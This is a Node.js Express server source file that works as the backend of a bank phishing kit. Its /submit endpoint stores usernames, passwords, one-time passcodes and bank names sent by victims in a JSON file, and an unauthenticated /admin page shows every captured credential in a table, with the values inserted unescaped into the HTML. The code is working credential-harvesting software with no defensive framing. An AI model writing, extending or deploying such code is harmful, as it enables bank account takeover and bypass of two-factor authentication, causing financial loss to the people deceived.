const express = require('express');
const cors = require('cors');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.get('/', (req, res) => {
  res.send('Backend is working!');
});
app.use(express.json());

const dataFile = path.join(__dirname, 'submissions.json');

let submissions = [];
if (fs.existsSync(dataFile)) {
  try {
    submissions = JSON.parse(fs.readFileSync(dataFile, 'utf8'));
  } catch (e) {
    submissions = [];
  }
}

function saveData() {
  fs.writeFileSync(dataFile, JSON.stringify(submissions, null, 2));
}

app.post('/submit', (req, res) => {
  const { username, password, otp, bank, stage } = req.body;
  const entry = {
    time: new Date().toISOString(),
    username: username || '',
    password: password || '',
    otp: otp || '',
    bank: bank || 'Unknown',
    stage: stage || 'full'
  };
  submissions.unshift(entry);
  saveData();
  console.log('Saved:', entry);
  res.json({ success: true });
});

app.get('/admin', (req, res) => {
  let html = `
    <html>
    <head><title>Admin</title>
    <style>
      body { font-family: Arial; padding: 20px; }
      table { border-collapse: collapse; width: 100%; }
      th, td { border: 1px solid #ddd; padding: 8px; text-align: left; }
      th { background: #0033A0; color: white; }
      tr:nth-child(even) { background: #f2f2f2; }
    </style>
    </head>
    <body>
    <h2>Entered Details</h2>
    <table>
      <tr><th>Time</th><th>Username</th><th>Password</th><th>OTP</th><th>Bank</th><th>Stage</th></tr>
  `;
  submissions.forEach(s => {
    html += `<tr>
      <td>${s.time}</td>
      <td>${s.username}</td>
      <td>${s.password}</td>
      <td>${s.otp}</td>
      <td>${s.bank || ''}</td>
      <td>${s.stage || ''}</td>
    </tr>`;
  });
  html += `</table></body></html>`;
  res.send(html);
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});